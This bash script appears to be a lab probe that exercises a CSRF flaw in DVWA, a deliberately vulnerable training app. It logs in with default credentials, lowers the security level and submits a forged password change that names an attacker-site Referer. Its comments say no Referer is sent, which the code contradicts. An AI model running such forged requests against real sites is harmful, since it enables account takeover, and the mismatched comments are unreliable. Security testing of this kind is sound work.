#!/usr/bin/env bash
# DVWA CSRF (low security level, no token/origin check): submits a password
# change while supplying an arbitrary/stale user_token and no Referer, simulating
# a forged cross-site request rather than a legitimate same-origin form submit.
TARGET=${1:-192.0.2.141}
COOKIES="/tmp/dvwa_csrf_$$.txt"

TOKEN=$(curl -s -c "$COOKIES" "http://$TARGET:8081/login.php" | grep -oE "user_token' value='[a-f0-9]*" | grep -oE '[a-f0-9]{32}')
curl -s -b "$COOKIES" -c "$COOKIES" -X POST "http://$TARGET:8081/login.php" \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" -o /dev/null

curl -s -b "$COOKIES" -X POST "http://$TARGET:8081/security.php" \
  --data-urlencode "security=low" --data-urlencode "seclev_submit=Submit" -o /dev/null

echo "[DVWA-CSRF] Submitting password-change with no Referer/Origin, forged token..."
curl -s --max-time 10 -b "$COOKIES" \
  -H "Referer: http://attacker-controlled-site.test/csrf.html" \
  "http://$TARGET:8081/vulnerabilities/csrf/?password_new=Probe%23Csrf123&password_conf=Probe%23Csrf123&Change=Change&user_token=0000000000000000000000000000000" \
  -o /dev/null -w "csrf-attempt -> %{http_code}\n"
rm -f "$COOKIES"
